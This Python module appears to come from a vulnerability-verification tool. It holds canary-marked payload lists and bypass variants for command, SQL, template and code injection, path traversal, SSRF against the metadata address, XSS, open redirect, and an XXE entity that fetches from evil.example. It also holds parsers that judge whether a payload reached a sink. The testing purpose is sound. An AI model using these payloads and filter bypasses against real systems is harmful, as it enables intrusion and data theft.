"""Attack payloads and the judges that decide whether one got through.

Three kinds of payload are used per vulnerability class:

  base      the plain attack; proves that a finding is real
  bypass    variations that beat common incomplete fixes (single-pass `replace`,
            deny-lists of one character, case-sensitive checks, wrong-context escaping)
  adaptive  built from the constants of the code under test, so a guard such as
            `if not url.startswith("https://api.example.com")` is attacked with
            `https://api.example.com@169.254.169.254/`

Judges look at what reached the sink in its own syntax (SQL tokens, shell quoting,
HTML attributes, URL host), not at whether the payload arrived unchanged: a fix that
mangles one attack but lets another through still fails.
"""

from __future__ import annotations

import ast
import ipaddress
import os
import posixpath
import re
from html.parser import HTMLParser
from urllib.parse import urlsplit

from aiverify.detectors.taint.knowledge import LAUNCHERS

CANARY = "AIVX7"
META = "169.254.169.254"

BASE = {
    # spaced, no spaces, $IFS, pipe, command substitution, backticks, newline
    "command_injection": ["x; echo AIVX7 #", "x;echo${IFS}AIVX7", "x|echo${IFS}AIVX7",
                          "$(echo${IFS}AIVX7)", "`echo${IFS}AIVX7`", "x\necho AIVX7"],
    "code_injection": ["__import__('os').getcwd() or 'AIVX7'"],
    "sql_injection": ["x' OR '1'='1' -- AIVX7", "0 OR 1=1 -- AIVX7"],
    "path_traversal": ["../../../../../etc/AIVX7"],
    # raw, and base64 for code that decodes before deserializing
    "deserialization": ["AIVX7-serialized-payload", "QUlWWDctc2VyaWFsaXplZC1wYXlsb2Fk"],
    # full URL, and a bare host for code that prepends the scheme itself
    "ssrf": [f"http://{META}/latest/meta-data/AIVX7", f"{META}/AIVX7"],
    "template_injection": ["{{ 7*7 }}AIVX7"],
    "xss": ["<script>AIVX7</script>"],
    "open_redirect": ["https://evil.example/AIVX7", "//evil.example/AIVX7"],
    "xxe": ['<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/AIVX7">]><r>&x;</r>'],
}

BYPASS = {
    "command_injection": ["x&&echo AIVX7", "x&echo${IFS}AIVX7", "x||echo AIVX7",
                          "x' ; echo AIVX7 ; '", 'x" ; echo AIVX7 ; "', 'x"$(echo AIVX7)"',
                          "x\r\necho AIVX7",
                          "::1%;echo AIVX7"],  # an IPv6 zone: ipaddress.ip_address() accepts it
    "code_injection": ["().__class__.__base__.__subclasses__() or 'AIVX7'",
                       "' + __import__('os').getcwd() + 'AIVX7",
                       "getattr(__builtins__, '__im'+'port__')('os') or 'AIVX7'"],
    "sql_injection": ['x" OR "1"="1" -- AIVX7', "x'/**/oR/**/1=1/**/--AIVX7", "x') OR 1=1 -- AIVX7",
                      "0/**/uNiOn/**/sElEcT/**/AIVX7", "x'\nOR\n1=1\n--AIVX7"],
    "path_traversal": ["/etc/AIVX7", "....//....//....//....//....//....//etc/AIVX7",
                       "..././..././..././..././..././..././etc/AIVX7",
                       "sub/../../../../../../etc/AIVX7", "./.././.././.././.././../etc/AIVX7",
                       "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fAIVX7"]
    + (["..\\..\\..\\..\\..\\etc\\AIVX7", "C:\\etc\\AIVX7"] if os.name == "nt" else []),
    "deserialization": ["41495658372d7061796c6f6164"],  # hex
    "ssrf": ["http://127.0.0.1/AIVX7", "http://localhost/AIVX7", "http://0.0.0.0/AIVX7",
             "http://2852039166/AIVX7", "http://0xA9FEA9FE/AIVX7", "http://127.1/AIVX7",
             f"http://[::ffff:{META}]/AIVX7", "http://[::1]/AIVX7", f"HTTP://{META}/AIVX7",
             f"http://user@{META}/AIVX7", "http://10.0.0.1/AIVX7", f"@{META}/AIVX7"],
    "template_injection": ["{{7*7}}AIVX7", "{% if 7*7 %}AIVX7{% endif %}",
                           "{{''.__class__}}AIVX7", "${7*7}AIVX7"],
    "xss": ["<img src=x onerror=AIVX7>", "<ScRiPt>AIVX7</sCrIpT>", "<svg/onload=AIVX7>",
            "<scr<script>ipt>AIVX7</scr</script>ipt>", '" onfocus=AIVX7 x="', "' onfocus=AIVX7 x='",
            "javascript:AIVX7"],
    "open_redirect": ["/\\evil.example/AIVX7", "\\\\evil.example/AIVX7", "///evil.example/AIVX7",
                      "/\t/evil.example/AIVX7", " https://evil.example/AIVX7",
                      "HtTpS://evil.example/AIVX7", "https:/\\evil.example/AIVX7",
                      "javascript:alert('AIVX7')"],
    "xxe": ['<!DOCTYPE r [<!ENTITY % p SYSTEM "http://evil.example/AIVX7">%p;]><r/>'],
}


# ------------------------------------------------------------ adaptive --

def _matching_text(pattern: str) -> str | None:
    """A short string the regular expression accepts, e.g. https://\\w+\\.example\\.com -> https://a.example.com"""
    try:
        from re import _constants as c, _parser
    except ImportError:  # Python 3.10
        import sre_constants as c
        import sre_parse as _parser

    def one(op, arg):
        if op is c.LITERAL:
            return chr(arg)
        if op is c.NOT_LITERAL:
            return "b" if arg == ord("a") else "a"
        if op is c.ANY:
            return "a"
        if op is c.IN:
            if arg[0][0] is c.NEGATE:
                return next((x for x in "a1-_" if not any(
                    (o is c.LITERAL and a == ord(x)) or (o is c.RANGE and a[0] <= ord(x) <= a[1])
                    or (o is c.CATEGORY and a in (c.CATEGORY_WORD,)) for o, a in arg[1:])), "-")
            o, a = arg[0]
            if o is c.LITERAL:
                return chr(a)
            if o is c.RANGE:
                return chr(a[0])
            return {c.CATEGORY_DIGIT: "1", c.CATEGORY_WORD: "a", c.CATEGORY_SPACE: " "}.get(a, "-")
        if op in (c.MAX_REPEAT, c.MIN_REPEAT) or str(op) == "POSSESSIVE_REPEAT":
            low, _, sub = arg
            return seq(sub) * low
        if op is c.SUBPATTERN:
            return seq(arg[-1])
        if op is c.BRANCH:
            return seq(arg[1][0])
        return ""  # anchors and look-arounds match no text

    def seq(items):
        return "".join(one(op, arg) for op, arg in items)
    try:
        text = seq(_parser.parse(pattern))
    except Exception:  # noqa: BLE001 - invalid or exotic pattern
        return None
    return text if 0 < len(text) <= 200 else None


def _constants(code: str) -> tuple[set, set, set]:
    """(prefixes, suffixes, other strings) the code compares input against."""
    pre, suf, other = set(), set(), set()
    try:
        tree = ast.parse(code)
    except SyntaxError:
        return pre, suf, other
    named = {t.id: n.value for n in ast.walk(tree) if isinstance(n, ast.Assign)
             for t in n.targets if isinstance(t, ast.Name)}

    def strings(node, depth=0):
        if isinstance(node, ast.Name) and node.id in named and depth < 3:
            yield from strings(named[node.id], depth + 1)
        elif isinstance(node, ast.BinOp):
            left, right = list(strings(node.left, depth)), list(strings(node.right, depth))
            yield from (a + b for a in left for b in right)
        elif isinstance(node, ast.Attribute) and node.attr == "sep":
            yield "/"
        elif isinstance(node, ast.Constant) and isinstance(node.value, str):
            yield node.value
        elif isinstance(node, (ast.Tuple, ast.List, ast.Set)):
            for e in node.elts:
                yield from strings(e, depth)
        elif isinstance(node, ast.Call) and node.args:  # frozenset({...}), os.path.abspath("...")
            yield from strings(node.args[0], depth)

    for n in ast.walk(tree):
        if isinstance(n, ast.Call) and n.args and (
                n.func.attr if isinstance(n.func, ast.Attribute) else getattr(n.func, "id", "")) in (
                "match", "search", "compile", "fullmatch"):
            pre.update(t for p in strings(n.args[0]) if (t := _matching_text(p)))
        if isinstance(n, ast.Call) and isinstance(n.func, ast.Attribute) and n.args:
            if n.func.attr in ("startswith", "removeprefix"):
                pre.update(strings(n.args[0]))
            elif n.func.attr in ("endswith", "removesuffix"):
                suf.update(strings(n.args[0]))
        elif isinstance(n, ast.Compare):
            for side in (n.left, *n.comparators):
                other.update(strings(side))
    return tuple({c for c in s if 0 < len(c) <= 200} for s in (pre, suf, other))


def adaptive(code: str, category: str) -> list[str]:
    """Payloads that satisfy the checks this particular code makes."""
    pre, suf, other = _constants(code)
    out = []
    core = BASE[category][:2]
    slash = "/" if category == "path_traversal" else ""
    for p in sorted(pre)[:4]:
        out += [p + slash + c for c in core]
        if category in ("ssrf", "open_redirect"):
            host = META if category == "ssrf" else "evil.example"
            out += [f"{p}@{host}/AIVX7", f"{p}.aivx7.evil.example/AIVX7"]
            if "://" not in p and not p.startswith("/"):
                out.append(f"http://{p}@{host}/AIVX7")
    for s in sorted(suf)[:4]:
        out += [c + s for c in core]
        out += [p + slash + c + s for p in sorted(pre)[:2] for c in core]
    if category in ("ssrf", "open_redirect"):
        host = META if category == "ssrf" else "evil.example"
        for h in sorted(other | suf)[:6]:
            h = h.split("://")[-1].strip("/")
            if "." in h and " " not in h:
                out += [f"http://{host}/AIVX7?{h}", f"http://{host}/{h}/AIVX7",
                        f"http://{h}@{host}/AIVX7", f"http://aivx7evil{h}/AIVX7",
                        f"http://{h}.aivx7.evil.example/AIVX7"]
    elif other:
        # "allowed" in value: the check passes when the constant is merely contained
        out += [core[0] + " " + o for o in sorted(other)[:4]]
    # unanchored / single-line regular expressions and first-character checks
    out += ["a" + core[0], "a1\n" + core[0], "1" + core[0], core[0] + "\n"]
    return out


def payloads(category: str, code: str = "", full: bool = True) -> list[str]:
    items = list(BASE[category])
    if full:
        items += BYPASS.get(category, []) + adaptive(code, category)
    return list(dict.fromkeys(items))


# -------------------------------------------------------------- judges --

def shell_injected(cmd: str) -> bool:
    """True if a POSIX shell would run the payload's `echo AIVX7` as a command:
    a separator (; | & newline) outside all quotes, or $(...)/backticks outside
    single quotes, followed by the canary."""
    single = double = False
    i = 0
    while i < len(cmd):
        ch = cmd[i]
        if ch == "\\" and not single:
            i += 2
            continue
        if ch == "'" and not double:
            single = not single
        elif ch == '"' and not single:
            double = not double
        elif not single and (cmd.startswith("$(", i) or ch == "`"):
            if CANARY in cmd[i:]:
                return True
        elif not single and not double and ch in ";|&\n":
            if CANARY in cmd[i:]:
                return True
        i += 1
    return False


_SHELLS = {"sh", "bash", "zsh", "dash", "ksh", "cmd", "cmd.exe", "powershell", "powershell.exe", "pwsh"}


def _command(v, record) -> bool:
    if isinstance(v, list):
        if not v:
            return False
        if record["shell"]:
            return shell_injected(" ".join(v))
        if CANARY in v[0]:
            return True  # the attacker picks the program
        programs = [posixpath.basename(x.replace("\\", "/")) for x in v]
        start = next((n for n, p in enumerate(programs) if p in _SHELLS), None)
        if start == 0 or start and programs[0] in LAUNCHERS:  # ["sh", "-c", script], ["sudo", "sh", "-c", script]
            for flag, script in zip(v[start + 1:], v[start + 2:]):
                if flag in ("-c", "-lc", "/c", "/C", "-Command"):
                    return shell_injected(script)
        return False
    if record["shell"] or record["sink"].startswith("os."):
        return shell_injected(v)
    return v.startswith("x; echo")


def sql_canary_is_code(query: str) -> bool:
    """True if the payload sits outside every quoted literal of the query text, that is,
    the database would parse it as SQL."""
    quote, i = None, 0
    while i < len(query):
        ch = query[i]
        if quote:
            if ch == quote:
                if query.startswith(quote * 2, i):
                    i += 2
                    continue
                quote = None
        elif ch in "'\"`":
            quote = ch
        elif query.startswith("AIVX7", i):
            return True
        i += 1
    return False


def _code(v: str) -> bool:
    if CANARY not in v:
        return False
    try:
        tree = ast.parse(v.strip(), mode="exec")
    except (SyntaxError, ValueError):
        return "__import__('os')" in v and "\\'" not in v
    for n in ast.walk(tree):
        if isinstance(n, ast.Call):
            f = n.func
            if isinstance(f, ast.Name) and f.id in ("__import__", "getattr"):
                return True
            if isinstance(f, ast.Attribute) and f.attr == "__subclasses__":
                return True
    return False


def host_of(url: str) -> str:
    """The host a browser or HTTP client would contact, '' for a relative URL."""
    url = re.sub(r"[\t\r\n]", "", url).lstrip("".join(map(chr, range(33))))
    url = url.replace("\\", "/")
    m = re.match(r"(?i)(https?|ftp):/*", url)
    if m:
        url = m.group(1) + "://" + url[m.end():]
    elif url.startswith("//"):
        url = "http://" + url.lstrip("/")
    try:
        return (urlsplit(url).hostname or "").lower()
    except ValueError:
        return ""


def _attacker_host(host: str) -> bool:
    return host == "evil.example" or host.endswith(".evil.example") or host.startswith("aivx7evil")


def internal_host(host: str) -> bool:
    if host == "localhost" or host.endswith(".localhost"):
        return True
    ip = None
    try:
        ip = ipaddress.ip_address(host)
    except ValueError:
        parts = host.split(".")
        try:  # inet_aton spellings: 2852039166, 0xA9FEA9FE, 127.1
            nums = [int(p, 0) if p.lower().startswith("0x") or p == "0" or not p.startswith("0")
                    else int(p, 8) for p in parts]
        except ValueError:
            return False
        if len(nums) > 4 or any(n < 0 for n in nums):
            return False
        value = nums[-1]
        for i, n in enumerate(nums[:-1]):
            value += n << (24 - 8 * i)
        if value > 0xFFFFFFFF:
            return False
        ip = ipaddress.ip_address(value)
    ip = getattr(ip, "ipv4_mapped", None) or ip
    return ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_unspecified


class _Html(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.hit = False
        self._script = False

    def handle_starttag(self, tag, attrs):
        self._script = tag == "script"
        for name, value in attrs:
            value = value or ""
            if name.startswith("on") and CANARY in value:
                self.hit = True
            if name in ("href", "src", "action", "formaction") and \
                    re.match(r"\s*javascript:", value, re.I) and CANARY in value:
                self.hit = True

    def handle_endtag(self, tag):
        if tag == "script":
            self._script = False

    def handle_data(self, data):
        if self._script and CANARY in data:
            self.hit = True


def html_injected(html: str) -> bool:
    p = _Html()
    p.feed(html)
    p.close()
    return p.hit


def _path(v: str, record: dict, bases: dict) -> bool:
    if os.name == "nt":
        v = re.sub(r"^[A-Za-z]:", "", v.replace("\\", "/"))
    if CANARY not in v:
        return False
    norm = posixpath.normpath(v)
    # Where a harmless file name ends up tells us the folder the code meant to stay in.
    base = bases.get((record.get("line"), record.get("sink")))
    if base is None:
        at = v.find("../")
        if at < 0:
            return False
        head = v[:at]
        base = posixpath.normpath(head if head.endswith("/") else posixpath.dirname(head) or ".") if head else ""
    if base == "":
        # The attacker supplies the whole path: arbitrary file access when it comes from a
        # remote request; for a local CLI user it is their own privilege.
        return record.get("phase") == "handler" and (".." in v or v.startswith("/"))
    if base == ".":
        return norm.startswith("../") or norm.startswith("/")
    return not norm.startswith(base.rstrip("/") + "/")


def benign_bases(records: list[dict]) -> dict:
    """Folder each path sink writes to for a harmless file name ('' = the whole path)."""
    out = {}
    for r in records:
        v = r.get("value")
        if r.get("kind") != "path_traversal" or not isinstance(v, str) or "AIVX7ok" not in v:
            continue
        if os.name == "nt":
            v = re.sub(r"^[A-Za-z]:", "", v.replace("\\", "/"))
        head = v[:v.index("AIVX7ok")]
        if head == "":
            base = ""
        elif head.endswith("/"):
            base = posixpath.normpath(head)
        else:
            base = posixpath.normpath(posixpath.dirname(head) or ".")
        out[(r.get("line"), r.get("sink"))] = base
    return out


BENIGN = {"path_traversal": "AIVX7ok"}


def proves(record: dict, category: str, bases: dict | None = None) -> bool:
    v = record.get("value")
    if v is None:
        return False
    if category == "command_injection":
        return _command(v, record)
    if isinstance(v, list):
        v = " ".join(v)
    if category == "code_injection":
        return _code(v)
    if category == "sql_injection":
        return sql_canary_is_code(v)
    if category == "path_traversal":
        return _path(v, record, bases or {})
    if category == "deserialization":
        return CANARY in v
    if category == "ssrf":
        host = host_of(v if "://" in v else "http://" + v)
        return CANARY.lower() in v.lower() and (internal_host(host) or _attacker_host(host))
    if category == "template_injection":
        return bool(re.search(r"\{\{.*?(7\*7|__class__).*?\}\}|\{%.*?7\*7.*?%\}|\$\{7\*7\}", v))
    if category == "xss":
        return html_injected(v)
    if category == "open_redirect":
        return CANARY.lower() in v.lower() and (
            _attacker_host(host_of(v)) or bool(re.match(r"\s*javascript:", v, re.I)))
    if category == "xxe":
        return "<!ENTITY" in v and CANARY in v
    return False
